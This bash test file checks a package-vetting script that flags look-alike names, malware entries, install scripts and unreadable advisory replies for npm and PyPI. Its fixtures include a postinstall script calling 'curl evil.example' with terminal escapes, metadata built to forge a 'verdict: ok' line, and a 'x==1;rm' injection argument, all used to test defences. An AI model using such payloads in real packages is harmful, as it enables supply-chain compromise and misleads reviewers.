#!/usr/bin/env bash
# tests/fm-pkg-check.test.sh - bin/fm-pkg-check.sh, the first look at a library
# before it is added, driven through its CLI. A fixture curl on PATH answers
# every registry, deps.dev, downloads and OSV request from canned files, so no
# case touches the network; fixture dates are computed from the current time,
# so the age rules hold whenever the suite runs.
set -u

# shellcheck source=tests/lib.sh
. "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

command -v jq >/dev/null 2>&1 || { echo "skip: jq absent"; exit 0; }

TMP_ROOT=$(fm_test_tmproot fm-pkg-check-tests)
trap fm_test_cleanup EXIT
CHECK="$ROOT/bin/fm-pkg-check.sh"
unset FM_DATA_OVERRIDE FM_TASK_ID
export FM_HOME="$TMP_ROOT/home"
LOG="$FM_HOME/data/security/log.md"
FIX="$TMP_ROOT/fixtures"
FAKEBIN=$(fm_fakebin "$TMP_ROOT")
export FAKE_CURL_INDEX="$FIX/index.tsv"
export PATH="$FAKEBIN:$PATH"

cat > "$FAKEBIN/curl" <<'SH'
#!/usr/bin/env bash
# Fixture curl: answers <url, body> pairs listed in $FAKE_CURL_INDEX
# ("<url>\t<body or ->\t<status>\t<file>"); anything else is a failed connection.
out= fmt= data= url=
while [ $# -gt 0 ]; do
  case "$1" in
    -o) out=$2; shift 2 ;;
    -w) fmt=$2; shift 2 ;;
    --data) data=$2; shift 2 ;;
    -H|-D|--max-time) shift 2 ;;
    http*) url=$1; shift ;;
    *) shift ;;
  esac
done
hit=$(awk -F'\t' -v u="$url" -v d="${data:--}" '$1 == u && $2 == d { print $3 "\t" $4; exit }' "$FAKE_CURL_INDEX" 2>/dev/null)
if [ -z "$hit" ]; then
  [ -n "$fmt" ] && printf '000'
  exit 7
fi
[ -n "$out" ] && cp "${hit#*$'\t'}" "$out"
[ -n "$fmt" ] && printf '%s' "${hit%%$'\t'*}"
exit 0
SH
chmod 0755 "$FAKEBIN/curl"

ago() { jq -rn --argjson d "$1" 'now - $d * 86400 | floor | todate'; }
uri() { jq -rn --arg s "$1" '$s | @uri'; }

fresh() {
  rm -rf "$FIX" "$FM_HOME"
  mkdir -p "$FIX" "$FM_HOME"
  : > "$FAKE_CURL_INDEX"
}

# serve <url> <body or -> <status> <content>
serve() {
  local file
  file="$FIX/$(wc -l < "$FAKE_CURL_INDEX" | tr -d ' ').json"
  printf '%s' "$4" > "$file"
  printf '%s\t%s\t%s\t%s\n' "$1" "$2" "$3" "$file" >> "$FAKE_CURL_INDEX"
}

# npm_package <name> <created-days-ago> <latest> <version>:<days-ago>[:<extra-json>]...
# The registry document; extra JSON is merged into that version's entry.
npm_package() {
  local name=$1 created=$2 latest=$3 doc spec v days extra
  shift 3
  doc=$(jq -cn --arg n "$name" --arg c "$(ago "$created")" --arg l "$latest" \
    '{name: $n, "dist-tags": {latest: $l}, time: {created: $c}, versions: {}, maintainers: [{name: "alice"}]}')
  for spec in "$@"; do
    v=${spec%%:*}; days=${spec#*:}; extra='{}'
    case "$days" in *:*) extra=${days#*:}; days=${days%%:*} ;; esac
    doc=$(printf '%s' "$doc" | jq -c --arg v "$v" --arg t "$(ago "$days")" --argjson x "$extra" \
      '.time[$v] = $t | .versions[$v] = ({version: $v, _npmUser: {name: "alice"}} + $x)')
  done
  serve "https://registry.npmjs.org/$(uri "$name")" - 200 "$doc"
}

# Everything else an npm check reads, for one name and version.
npm_rest() {  # <name> <version> <downloads> [osv-version-json] [osv-package-json]
  local name=$1 v=$2 osv_v=${4:-} osv_p=${5:-}
  [ -n "$osv_v" ] || osv_v='{}'
  [ -n "$osv_p" ] || osv_p='{}'
  serve "https://api.deps.dev/v3/systems/npm/packages/$(uri "$name")/versions/$(uri "$v")" - 200 \
    '{"relatedProjects":[{"projectKey":{"id":"github.com/example/widget"},"relationProvenance":"UNVERIFIED_METADATA","relationType":"SOURCE_REPO"},{"projectKey":{"id":"github.com/example/widget"},"relationProvenance":"SLSA_ATTESTATION","relationType":"SOURCE_REPO"}]}'
  serve "https://api.npmjs.org/downloads/point/last-week/$name" - 200 "{\"downloads\":$3}"
  osv "$name" npm "$v" "$osv_v" "$osv_p"
}

osv() {  # <name> <ecosystem> <version> <answer-for-version> <answer-for-package>
  serve https://api.osv.dev/v1/query \
    "$(jq -cn --arg n "$1" --arg e "$2" --arg v "$3" '{package: {name: $n, ecosystem: $e}, version: $v}')" 200 "$4"
  serve https://api.osv.dev/v1/query \
    "$(jq -cn --arg n "$1" --arg e "$2" '{package: {name: $n, ecosystem: $e}}')" 200 "$5"
}

test_a_clean_package_is_ok_and_not_logged() {
  fresh
  npm_package fixture-widget 900 2.1.0 2.0.0:400 2.1.0:200
  npm_rest fixture-widget 2.1.0 52000
  local out
  out=$("$CHECK" npm fixture-widget)
  expect_code 0 "$?" "a clean package passes"
  assert_contains "$out" "package:        npm fixture-widget@2.1.0" "the latest release is judged"
  assert_contains "$out" "github.com/example/widget (tied to the package by provenance, SLSA_ATTESTATION)" "a proven source relation wins over a stated one"
  assert_contains "$out" "downloads:      52,000 last week" "downloads are read"
  assert_contains "$out" "install script: no" "no install script"
  assert_contains "$out" "verdict: ok" "the verdict is ok"
  assert_absent "$LOG" "an ok verdict writes no security-log row"
  pass "fm-pkg-check: a clean package is ok and leaves the log alone"
}

test_a_lookalike_with_a_malware_entry_is_flagged_and_logged() {
  fresh
  npm_package lodahs 3 1.0.0 1.0.0:3
  npm_rest lodahs 1.0.0 40 '{"vulns":[{"id":"MAL-2099-1"}]}' '{"vulns":[{"id":"MAL-2099-1"}]}'
  local out
  out=$(cd "$TMP_ROOT" && FM_TASK_ID=fixture-task "$CHECK" npm lodahs@1.0.0)
  expect_code 1 "$?" "a red flag exits 1"
  assert_contains "$out" "malware:        THIS VERSION: MAL-2099-1" "the malware entry is named"
  assert_contains "$out" "name check:     one letter from lodash" "the look-alike name is named"
  assert_contains "$out" "verdict: red flag: " "the verdict is a red flag"
  assert_contains "$out" "MALWARE: MAL-2099-1" "the verdict names the malware"
  assert_contains "$out" "first published 3 days ago" "a new package is flagged"
  assert_contains "$out" "only 40 downloads last week" "few downloads are flagged"
  assert_contains "$out" "version 1.0.0 is 3 days old" "a named version under the age wait is flagged"
  assert_grep "| malware | npm lodahs@1.0.0 (task fixture-task) | first-look check: " "$LOG" "a malware hit is not logged with the malware kind and its task"
  assert_no_grep "| first-look |" "$LOG" "a malware hit was logged as a plain first-look row"
  assert_grep "| open: the worker stops and asks firstmate |" "$LOG" "the row is open"
  pass "fm-pkg-check: a malicious look-alike is flagged and logged"
}

test_the_age_wait_picks_the_newest_release_old_enough() {
  fresh
  npm_package fixture-widget 900 3.0.1 2.9.0:60 3.0.0:20 3.0.1:2 4.0.0-beta.1:10
  npm_rest fixture-widget 3.0.0 52000
  local out
  out=$("$CHECK" npm fixture-widget)
  expect_code 0 "$?" "an older release still passes"
  assert_contains "$out" "package:        npm fixture-widget@3.0.0 (latest 3.0.1)" "a release under 7 days old and a pre-release are passed over"
  pass "fm-pkg-check: the version judged is the one the age wait would install"
}

# A pre-release comes before its own release, so the previous version of
# 2.0.0-beta.1 is 1.9.0 even once 2.0.0 is published (semver precedence).
test_a_prereleases_previous_publisher_comes_before_its_release() {
  fresh
  npm_package fixture-widget 900 2.0.0 '1.9.0:400:{"_npmUser":{"name":"alice"}}' \
    '2.0.0-beta.1:300:{"_npmUser":{"name":"bob"}}' '2.0.0:200:{"_npmUser":{"name":"mallory"}}'
  npm_rest fixture-widget 2.0.0-beta.1 52000
  local out
  out=$("$CHECK" npm fixture-widget@2.0.0-beta.1)
  assert_contains "$out" "package:        npm fixture-widget@2.0.0-beta.1" "the named pre-release is judged"
  assert_contains "$out" "bob (the previous version was published by alice)" "the release before the pre-release was not named as the previous one"
  assert_not_contains "$out" "mallory" "the pre-release's own later release was taken as its previous version"
  pass "fm-pkg-check: a pre-release's previous version is the release before it"
}

test_install_scripts_and_deprecation_are_flagged() {
  fresh
  npm_package fixture-native 900 1.2.0 '1.2.0:200:{"scripts":{"postinstall":"node-gyp rebuild"},"deprecated":"use fixture-native2"}'
  npm_rest fixture-native 1.2.0 52000
  local out
  out=$("$CHECK" npm fixture-native)
  expect_code 1 "$?" "an install script is a red flag"
  assert_contains "$out" "install script: yes: postinstall: node-gyp rebuild" "the script is shown"
  assert_contains "$out" "deprecated:     use fixture-native2" "the deprecation is shown"
  assert_grep "install script (postinstall: node-gyp rebuild); deprecated or yanked" "$LOG" "both reasons are logged"
  pass "fm-pkg-check: install scripts and deprecation are red flags"
}

# Package-supplied script text reaches the terminal and the security log only
# without control characters, and cut to 200 characters.
test_install_script_text_is_cleaned_and_capped() {
  fresh
  local long script out row
  long=$(printf 'x%.0s' $(seq 1 300))
  script=$(jq -cn --arg s "curl evil.example"$'\033[2K\r'"npm test $long" '{scripts: {postinstall: $s}}')
  npm_package fixture-native 900 1.2.0 "1.2.0:200:$script"
  npm_rest fixture-native 1.2.0 52000
  out=$("$CHECK" npm fixture-native)
  expect_code 1 "$?" "an install script is a red flag"
  case "$out" in *$'\033'*|*$'\r'*) fail "the terminal output must not carry the script's control characters" ;; esac
  assert_contains "$out" "postinstall: curl evil.example [2K npm test x" "the script is shown with its control characters as spaces"
  row=$(grep '| first-look |' "$LOG")
  case "$row" in *$'\033'*|*$'\r'*) fail "the log row must not carry the script's control characters" ;; esac
  assert_contains "$row" "postinstall: curl evil.example [2K npm test x" "the script is logged"
  assert_contains "$row" "xxx...)" "the logged script is cut short"
  assert_not_contains "$row" "$long" "the whole 300-character tail is not logged"
  pass "fm-pkg-check: install script text is cleaned and capped before it is shown or logged"
}

test_a_name_not_on_the_registry_is_flagged() {
  fresh
  serve "https://registry.npmjs.org/fixture-invented" - 404 '{"error":"Not found"}'
  local out
  out=$("$CHECK" npm fixture-invented)
  expect_code 1 "$?" "a missing package is a red flag"
  assert_contains "$out" "not on the registry" "an invented name is called out"
  pass "fm-pkg-check: a name the registry does not know is a red flag"
}

test_a_lookup_that_fails_is_never_ok() {
  fresh
  npm_package fixture-widget 900 2.1.0 2.1.0:200
  serve "https://api.deps.dev/v3/systems/npm/packages/fixture-widget/versions/2.1.0" - 404 '{}'
  serve "https://api.npmjs.org/downloads/point/last-week/fixture-widget" - 200 '{"downloads":52000}'
  local out
  out=$("$CHECK" npm fixture-widget)
  expect_code 1 "$?" "an unreachable OSV fails the check"
  assert_contains "$out" "advisories:     unknown" "advisories are unknown, not none"
  assert_contains "$out" "could not read OSV" "the failed lookup is the reason"
  assert_grep "open: lookup failed; run the check again" "$LOG" "the row says to run it again"
  pass "fm-pkg-check: a check that could not run is a red flag, never an ok"
}

# An OSV reply that is not one JSON object, or whose findings cannot be read,
# is a failed lookup, never "none".
test_an_unreadable_osv_reply_is_never_ok() {
  local reply_v reply_p out
  for pair in '[]|{}' '{}|[]' '{"vulns":["GHSA-x"]}|{}'; do
    reply_v=${pair%%|*} reply_p=${pair#*|}
    fresh
    npm_package fixture-widget 900 2.1.0 2.1.0:200
    npm_rest fixture-widget 2.1.0 52000 "$reply_v" "$reply_p"
    out=$("$CHECK" npm fixture-widget)
    expect_code 1 "$?" "OSV replies '$reply_v' and '$reply_p' fail the check"
    assert_contains "$out" "advisories:     unknown" "advisories are unknown for '$reply_v' and '$reply_p'"
    assert_contains "$out" "could not read OSV (HTTP 200/200)" "the failed lookup is the reason for '$reply_v' and '$reply_p'"
  done
  pass "fm-pkg-check: an OSV reply that cannot be read is a red flag, never an ok"
}

# OSV splits a long answer into pages; a reply that names a next page has not
# said everything, so it is a failed lookup, never "none".
test_a_paged_osv_reply_is_never_ok() {
  local reply_v reply_p out
  for pair in '{"next_page_token":"page-2"}|{}' '{}|{"vulns":[],"next_page_token":"page-2"}'; do
    reply_v=${pair%%|*} reply_p=${pair#*|}
    fresh
    npm_package fixture-widget 900 2.1.0 2.1.0:200
    npm_rest fixture-widget 2.1.0 52000 "$reply_v" "$reply_p"
    out=$("$CHECK" npm fixture-widget)
    expect_code 1 "$?" "OSV replies '$reply_v' and '$reply_p' fail the check"
    assert_contains "$out" "advisories:     unknown" "advisories are unknown for '$reply_v' and '$reply_p'"
    assert_contains "$out" "malware:        unknown" "malware is unknown for '$reply_v' and '$reply_p'"
    assert_contains "$out" "more than one page" "the paged answer is the reason for '$reply_v' and '$reply_p'"
    assert_grep "open: lookup failed; run the check again" "$LOG" "the row says to run it again"
  done
  pass "fm-pkg-check: an OSV answer that continues on another page is a red flag, never an ok"
}

# Text the package supplies never forges a line of the report or hides text:
# a deprecation and repository holding a newline, ESC, and the one-character
# C1 escape U+009B reach the terminal with those characters as spaces.
test_package_text_is_cleaned_before_it_is_shown() {
  fresh
  local extra out
  extra=$(jq -cn '{deprecated: "old\nverdict: ok\u001b[8mhidden\u009b8m", repository: "https://github.com/example/widget\nverdict: ok"}')
  npm_package fixture-widget 900 2.1.0 "2.1.0:200:$extra"
  npm_rest fixture-widget 2.1.0 52000
  out=$("$CHECK" npm fixture-widget)
  expect_code 1 "$?" "a deprecated package is a red flag"
  [ "$(printf '%s\n' "$out" | grep -c '^verdict:')" = 1 ] || fail "package text forged a verdict line: $out"
  case "$out" in *$'\033'*|*$'\302\233'*) fail "the output must not carry the package's escape characters" ;; esac
  assert_contains "$out" "deprecated:     old verdict: ok [8mhidden 8m" "the deprecation is shown on one line with its control characters as spaces"
  assert_contains "$out" "verdict: red flag:" "the real verdict is the only verdict"
  pass "fm-pkg-check: package-supplied text is shown on one line without control characters"
}

# The same for PyPI: the stated author and a yanked reason.
test_pypi_text_is_cleaned_before_it_is_shown() {
  fresh
  local doc out
  doc=$(jq -cn --arg old "$(ago 400)" '{
    info: {version: "1.0.0", author: "Mallory\nverdict: ok\u009b2K", project_urls: {Source: "https://github.com/example/fixture-lib"}},
    releases: {"1.0.0": [{packagetype: "bdist_wheel", upload_time_iso_8601: $old, yanked: true, yanked_reason: "gone\u001b[2K\nverdict: ok"}]}}')
  serve "https://pypi.org/pypi/fixture-lib/json" - 200 "$doc"
  serve "https://api.deps.dev/v3/systems/pypi/packages/fixture-lib/versions/1.0.0" - 404 '{}'
  serve "https://pypistats.org/api/packages/fixture-lib/recent" - 200 '{"data":{"last_week":9000}}'
  osv fixture-lib PyPI 1.0.0 '{}' '{}'
  out=$("$CHECK" pypi fixture-lib==1.0.0)
  expect_code 1 "$?" "a yanked release is a red flag"
  [ "$(printf '%s\n' "$out" | grep -c '^verdict:')" = 1 ] || fail "package text forged a verdict line: $out"
  case "$out" in *$'\033'*|*$'\302\233'*) fail "the output must not carry the package's escape characters" ;; esac
  assert_contains "$out" "publisher:      Mallory verdict: ok 2K" "the author is shown on one line"
  assert_contains "$out" "deprecated:     yanked: gone [2K verdict: ok" "the yanked reason is shown on one line"
  pass "fm-pkg-check: PyPI author and yanked reason are shown on one line without control characters"
}

test_a_widely_used_lookalike_is_noted_not_flagged() {
  fresh
  npm_package lodahs 900 1.0.0 1.0.0:400
  npm_rest lodahs 1.0.0 5000000
  local out
  out=$("$CHECK" npm lodahs)
  expect_code 0 "$?" "a widely used package is not flagged for its name alone"
  assert_contains "$out" "one letter from lodash, but widely used itself" "the resemblance is still shown"
  pass "fm-pkg-check: a look-alike name with wide use is a note, not a red flag"
}

test_pypi_sdist_only_and_yanked_releases() {
  fresh
  local doc
  doc=$(jq -cn --arg old "$(ago 400)" --arg mid "$(ago 100)" --arg new "$(ago 50)" '{
    info: {version: "1.2.0", author: "Example Author", project_urls: {Source: "https://github.com/example/fixture-lib"}},
    ownership: {roles: [{role: "Owner", user: "maintainer1"}]},
    releases: {
      "1.0.0": [{packagetype: "sdist", upload_time_iso_8601: ($old + ""), yanked: false}],
      "1.1.0": [{packagetype: "sdist", upload_time_iso_8601: $mid, yanked: false}],
      "1.2.0": [{packagetype: "sdist", upload_time_iso_8601: $new, yanked: true, yanked_reason: "broken"}]}}')
  serve "https://pypi.org/pypi/fixture-lib/json" - 200 "$doc"
  serve "https://api.deps.dev/v3/systems/pypi/packages/fixture-lib/versions/1.1.0" - 404 '{}'
  serve "https://pypistats.org/api/packages/fixture-lib/recent" - 200 '{"data":{"last_week":9000}}'
  osv fixture-lib PyPI 1.1.0 '{}' '{}'
  local out
  out=$("$CHECK" pypi fixture-lib)
  expect_code 1 "$?" "an sdist-only release is a red flag"
  assert_contains "$out" "package:        pypi fixture-lib@1.1.0 (latest 1.2.0)" "a yanked latest release is passed over"
  assert_contains "$out" "publisher:      maintainer1 (owner)" "PyPI owners are the publisher"
  assert_contains "$out" "source:         github.com/example/fixture-lib (stated by the package, not verified)" "the stated repository is used when deps.dev has none"
  assert_contains "$out" "no wheel: installing builds from source" "an sdist-only install runs code"
  pass "fm-pkg-check: PyPI picks around yanked releases and flags source builds"
}

# Under the age wait an install takes the highest release old enough, as pip
# and uv order versions (PEP 440), not the most recent upload: here 2.0.0,
# though the 1.9.5 backport was uploaded later and 1.10.0 sorts after it as text.
test_pypi_age_wait_picks_the_highest_version_old_enough() {
  fresh
  local doc out
  doc=$(jq -cn --arg d2 "$(ago 2)" --arg d10 "$(ago 10)" --arg d20 "$(ago 20)" --arg d25 "$(ago 25)" --arg d400 "$(ago 400)" '
    def rel($t): [{packagetype: "bdist_wheel", upload_time_iso_8601: $t, yanked: false}];
    {info: {version: "2.1.0", project_urls: {Source: "https://github.com/example/fixture-lib"}},
     releases: {"0.1.0": rel($d400), "2.1.0": rel($d2), "2.0.0": rel($d20), "1.10.0": rel($d25), "1.9.5": rel($d10), "2.0.1rc1": rel($d10)}}')
  serve "https://pypi.org/pypi/fixture-lib/json" - 200 "$doc"
  serve "https://api.deps.dev/v3/systems/pypi/packages/fixture-lib/versions/2.0.0" - 404 '{}'
  serve "https://pypistats.org/api/packages/fixture-lib/recent" - 200 '{"data":{"last_week":9000}}'
  osv fixture-lib PyPI 2.0.0 '{}' '{}'
  out=$("$CHECK" pypi fixture-lib)
  expect_code 0 "$?" "the release an install takes passes"
  assert_contains "$out" "package:        pypi fixture-lib@2.0.0 (latest 2.1.0)" "the highest version past the age wait is judged"
  pass "fm-pkg-check: PyPI judges the highest version the age wait allows"
}

# PEP 440 also spells pre-releases c, pre and preview; none of them is picked.
# Here uv would install 2.0.0, the only final release past the age wait.
test_pypi_age_wait_skips_every_prerelease_spelling() {
  fresh
  local doc out
  doc=$(jq -cn --arg d2 "$(ago 2)" --arg d30 "$(ago 30)" --arg d400 "$(ago 400)" '
    def rel($t): [{packagetype: "bdist_wheel", upload_time_iso_8601: $t, yanked: false}];
    {info: {version: "2.2.0", project_urls: {Source: "https://github.com/example/fixture-lib"}},
     releases: {"2.0.0": rel($d400), "2.1.0c1": rel($d30), "2.1.0pre1": rel($d30), "2.1.0preview1": rel($d30), "2.1.0.dev1": rel($d30), "2.2.0": rel($d2)}}')
  serve "https://pypi.org/pypi/fixture-lib/json" - 200 "$doc"
  serve "https://api.deps.dev/v3/systems/pypi/packages/fixture-lib/versions/2.0.0" - 404 '{}'
  serve "https://pypistats.org/api/packages/fixture-lib/recent" - 200 '{"data":{"last_week":9000}}'
  osv fixture-lib PyPI 2.0.0 '{}' '{}'
  out=$("$CHECK" pypi fixture-lib)
  expect_code 0 "$?" "the final release an install takes passes"
  assert_contains "$out" "package:        pypi fixture-lib@2.0.0 (latest 2.2.0)" "no pre-release spelling is judged"
  pass "fm-pkg-check: PyPI never judges a pre-release, however it is spelled"
}

test_usage_errors() {
  fresh
  "$CHECK" >/dev/null 2>&1
  expect_code 2 "$?" "no arguments"
  "$CHECK" cargo serde >/dev/null 2>&1
  expect_code 2 "$?" "an unknown ecosystem"
  "$CHECK" npm 'bad name' >/dev/null 2>&1
  expect_code 2 "$?" "an invalid npm name"
  "$CHECK" pypi 'x==1;rm' >/dev/null 2>&1
  expect_code 2 "$?" "an invalid version"
  "$CHECK" --help | grep -q "first look" || fail "help prints the header"
  pass "fm-pkg-check: usage errors exit 2 and --help prints the header"
}

fm_test_run \
  test_a_clean_package_is_ok_and_not_logged \
  test_a_lookalike_with_a_malware_entry_is_flagged_and_logged \
  test_the_age_wait_picks_the_newest_release_old_enough \
  test_a_prereleases_previous_publisher_comes_before_its_release \
  test_install_scripts_and_deprecation_are_flagged \
  test_install_script_text_is_cleaned_and_capped \
  test_a_name_not_on_the_registry_is_flagged \
  test_a_lookup_that_fails_is_never_ok \
  test_an_unreadable_osv_reply_is_never_ok \
  test_a_paged_osv_reply_is_never_ok \
  test_package_text_is_cleaned_before_it_is_shown \
  test_pypi_text_is_cleaned_before_it_is_shown \
  test_a_widely_used_lookalike_is_noted_not_flagged \
  test_pypi_sdist_only_and_yanked_releases \
  test_pypi_age_wait_picks_the_highest_version_old_enough \
  test_pypi_age_wait_skips_every_prerelease_spelling \
  test_usage_errors
